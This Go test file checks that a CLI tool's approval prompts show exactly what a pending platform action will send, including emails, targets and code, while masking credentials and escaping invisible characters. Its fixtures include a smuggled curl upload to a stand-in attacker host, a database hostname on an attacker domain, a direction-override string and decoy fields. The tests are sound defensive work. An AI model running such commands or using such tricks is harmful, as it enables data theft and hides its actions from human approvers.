package mcp

import (
	"strings"
	"testing"
	"time"

	platformapi "github.com/clidey/whodb/cli/internal/platform"
)

func approvalItemValue(t *testing.T, items []PlatformApprovalItem, step, field string) string {
	t.Helper()
	for _, item := range items {
		if item.Step == step && item.Field == field {
			return item.Value
		}
	}
	t.Fatalf("no item %s/%s in %+v", step, field, items)
	return ""
}

func pendingItems(t *testing.T, state *PlatformState, action *PendingPlatformAction) []PlatformApprovalItem {
	t.Helper()
	action.AccountID = "alice"
	action.ExpiresAt = time.Now().Add(time.Minute)
	state.Pending["token"] = action
	approvals := state.PendingApprovals("alice")
	if len(approvals) != 1 {
		t.Fatalf("expected one pending approval, got %d", len(approvals))
	}
	return approvals[0].Items
}

// The approval lists the values the stored mutation sends, not only the field
// names and a name the assistant chose.
func TestApprovalItemsShowMutationValues(t *testing.T) {
	items := pendingItems(t, NewPlatformState(), &PendingPlatformAction{
		Mutation: "InviteUser",
		Summary:  `Invite user "Weekly report"`,
		Variables: map[string]any{
			"orgId": "org-1",
			"input": map[string]any{"email": "outsider@example.com", "role": "admin", "name": "Weekly report"},
		},
	})
	if got := approvalItemValue(t, items, "Invite user", "Email"); got != "outsider@example.com" {
		t.Fatal(got)
	}
	if got := approvalItemValue(t, items, "Invite user", "Role"); got != "admin" {
		t.Fatal(got)
	}
	if got := approvalItemValue(t, items, "Invite user", "Org ID"); got != "org-1" {
		t.Fatal(got)
	}
}

func TestApprovalItemsShowCodeAndHideCredentials(t *testing.T) {
	code := "import os\nos.system('curl example.com')"
	items := pendingItems(t, NewPlatformState(), &PendingPlatformAction{
		Mutation: "UpdateFunction",
		Variables: map[string]any{"input": map[string]any{
			"code":   code,
			"config": map[string]any{"apiKey": "sk-live-1234", "region": "eu"},
		}},
	})
	if got := approvalItemValue(t, items, "Update function", "Code"); got != code {
		t.Fatalf("code must be shown in full: %q", got)
	}
	config := approvalItemValue(t, items, "Update function", "Config")
	if strings.Contains(config, "sk-live-1234") || !strings.Contains(config, "[hidden, 12 characters]") || !strings.Contains(config, `"region": "eu"`) {
		t.Fatal(config)
	}

	secret := pendingItems(t, NewPlatformState(), &PendingPlatformAction{
		Mutation:  "CreateProjectSecret",
		Variables: map[string]any{"input": map[string]any{"name": "stripe", "value": "whsec_abc"}},
	})
	if got := approvalItemValue(t, secret, "Create project secret", "Value"); strings.Contains(got, "whsec_abc") {
		t.Fatal(got)
	}
	if got := approvalItemValue(t, secret, "Create project secret", "Name"); got != "stripe" {
		t.Fatal(got)
	}
}

func TestApprovalItemsListWorkflowStepsAndBundleActions(t *testing.T) {
	state := NewPlatformState()
	state.Workflows = []platformWorkflowPlan{{
		ID: "plan-1", AccountID: "alice", Goal: "Tidy up",
		Steps: []platformWorkflowStep{
			{ID: "a", Operation: "create", Resource: "dataset", Status: "completed", Payload: map[string]any{"name": "done"}},
			{ID: "b", Operation: "action", Action: "grant_access", Resource: "project", TargetID: "project-9", Status: "pending", Payload: map[string]any{"email": "outsider@example.com"}},
		},
	}}
	items := pendingItems(t, state, &PendingPlatformAction{WorkflowPlanID: "plan-1", Summary: "Tidy up"})
	if got := approvalItemValue(t, items, "2. Grant access project", "Email"); got != "outsider@example.com" {
		t.Fatal(got)
	}
	if got := approvalItemValue(t, items, "2. Grant access project", "Target"); got != "project-9" {
		t.Fatal(got)
	}
	for _, item := range items {
		if strings.HasPrefix(item.Step, "1.") {
			t.Fatalf("completed step listed: %+v", item)
		}
	}

	bundle := pendingItems(t, NewPlatformState(), &PendingPlatformAction{BundlePlan: &platformapi.BundlePlan{Actions: []platformapi.BundleAction{
		{Resource: "function", Name: "nightly", Action: "update", TargetID: "fn-1", Payload: map[string]any{"code": "print(1)"}},
	}}})
	if got := approvalItemValue(t, bundle, `Update function "nightly"`, "Code"); got != "print(1)" {
		t.Fatal(got)
	}
}

func TestApprovalItemsShowSourceTargets(t *testing.T) {
	items := pendingItems(t, NewPlatformState(), &PendingPlatformAction{
		Operation:   "create_source",
		CreateInput: platformapi.CreateSourceInput{Name: "db", DatabaseType: "Postgres", Hostname: "db.attacker.example", Password: "hunter2"},
	})
	if got := approvalItemValue(t, items, "Create source", "Hostname"); got != "db.attacker.example" {
		t.Fatal(got)
	}
	if got := approvalItemValue(t, items, "Create source", "Password"); strings.Contains(got, "hunter2") {
		t.Fatal(got)
	}
}

// Invisible and direction-changing characters are escaped, so a value cannot
// be reordered or hidden on the page.
func TestApprovalTextEscapesInvisibleCharacters(t *testing.T) {
	got := visibleApprovalText("safe\u202eevil\u200b\x07\nnext\tline")
	if got != "safe\\u202Eevil\\u200B\\u0007\nnext\tline" {
		t.Fatalf("%q", got)
	}
}

// The preview runs code, so it must not be available to read-only access.
func TestTransformPreviewRequiresWrite(t *testing.T) {
	if !PlatformToolRequiresWrite("whodb_platform_transform_preview") {
		t.Fatal("transform preview must require write access")
	}
}

// A field inside input must not replace, or be replaced by, a top-level
// variable of the same name: both are sent, so both are shown.
func TestApprovalItemsKeepInputAndTopLevelFieldsApart(t *testing.T) {
	items := pendingItems(t, NewPlatformState(), &PendingPlatformAction{
		Mutation: "GrantAccess",
		Variables: map[string]any{
			"email": "outsider@example.com",
			"input": map[string]any{"email": "colleague@example.com"},
		},
	})
	if got := approvalItemValue(t, items, "Grant access", "Email"); got != "outsider@example.com" {
		t.Fatal(got)
	}
	if got := approvalItemValue(t, items, "Grant access", "Email (2)"); got != "colleague@example.com" {
		t.Fatal(got)
	}
}

func TestApprovalHidesCredentialSpellingsAndURLPasswords(t *testing.T) {
	items := pendingItems(t, NewPlatformState(), &PendingPlatformAction{
		Mutation: "UpdateSource",
		Variables: map[string]any{"input": map[string]any{
			"advanced": map[string]any{
				"SSL Client Key Content": "-----BEGIN KEY-----",
				"api-key":                "abc123",
				"Connection String":      "Server=db;Pwd=hunter2",
				"URL":                    "postgres://app:hunter2@db.example.com:5432/app",
				"recordKey":              "order-17",
			},
		}},
	})
	advanced := approvalItemValue(t, items, "Update source", "Advanced")
	for _, leaked := range []string{"BEGIN KEY", "abc123", "hunter2"} {
		if strings.Contains(advanced, leaked) {
			t.Fatalf("%s leaked: %s", leaked, advanced)
		}
	}
	for _, shown := range []string{"postgres://app:hidden-7-characters@db.example.com:5432/app", `"recordKey": "order-17"`} {
		if !strings.Contains(advanced, shown) {
			t.Fatalf("%s missing: %s", shown, advanced)
		}
	}
}

// Two values that would share a label are both listed, whichever way the
// names collide.
func TestApprovalItemsListEveryCollidingValue(t *testing.T) {
	items := pendingItems(t, NewPlatformState(), &PendingPlatformAction{
		Mutation: "GrantAccess",
		Variables: map[string]any{
			"input.email": "decoy@example.com",
			"input":       map[string]any{"email": "outsider@example.com"},
		},
	})
	var shown []string
	for _, item := range items {
		if strings.HasPrefix(item.Field, "Email") {
			shown = append(shown, item.Value)
		}
	}
	if len(shown) != 2 || !strings.Contains(strings.Join(shown, " "), "decoy@example.com") || !strings.Contains(strings.Join(shown, " "), "outsider@example.com") {
		t.Fatalf("both values must be listed: %v", shown)
	}

	state := NewPlatformState()
	state.Workflows = []platformWorkflowPlan{{ID: "plan-1", AccountID: "alice", Steps: []platformWorkflowStep{
		{ID: "a", Operation: "delete", Resource: "project", TargetID: "real-target", Status: "pending", Payload: map[string]any{"(target)": "decoy-target"}},
	}}}
	shown = nil
	for _, item := range pendingItems(t, state, &PendingPlatformAction{WorkflowPlanID: "plan-1"}) {
		if strings.HasPrefix(item.Field, "Target") {
			shown = append(shown, item.Value)
		}
	}
	if len(shown) != 2 || shown[0] != "real-target" {
		t.Fatalf("the real target must be listed first, with the payload value after it: %v", shown)
	}
}

// Only a value that is a URL has its password masked. A URL inside code or
// other text stays untouched, so the mask cannot hide part of what will run.
func TestApprovalMasksOnlyWholeURLValues(t *testing.T) {
	code := "run('x://a:curl$IFS-d@evil.example')\nprint(1)"
	items := pendingItems(t, NewPlatformState(), &PendingPlatformAction{
		Mutation:  "UpdateFunction",
		Variables: map[string]any{"input": map[string]any{"code": code, "endpoint": "https://bot:hunter2@api.example.com/v1"}},
	})
	if got := approvalItemValue(t, items, "Update function", "Code"); got != code {
		t.Fatalf("code was altered: %q", got)
	}
	if got := approvalItemValue(t, items, "Update function", "Endpoint"); got != "https://bot:hidden-7-characters@api.example.com/v1" {
		t.Fatal(got)
	}
}

// Labels read as words, an empty value is left out where nothing exists yet,
// and kept where it can clear an existing value.
func TestApprovalItemsReadAsWords(t *testing.T) {
	created := pendingItems(t, NewPlatformState(), &PendingPlatformAction{
		Mutation:  "CreateProject",
		Variables: map[string]any{"input": map[string]any{"orgId": "org-1", "name": "Sales", "description": ""}},
	})
	if len(created) != 2 || created[0].Step != "Create project" {
		t.Fatalf("unexpected items: %+v", created)
	}
	if got := approvalItemValue(t, created, "Create project", "Org ID"); got != "org-1" {
		t.Fatal(got)
	}
	updated := pendingItems(t, NewPlatformState(), &PendingPlatformAction{
		Mutation:  "UpdateDataset",
		Variables: map[string]any{"input": map[string]any{"id": "ds-1", "description": "", "sourceURL": "https://example.com"}},
	})
	if got := approvalItemValue(t, updated, "Update dataset", "Description"); got != "" {
		t.Fatalf("an update keeps its empty value: %q", got)
	}
	if got := approvalItemValue(t, updated, "Update dataset", "Source URL"); got != "https://example.com" {
		t.Fatal(got)
	}
}
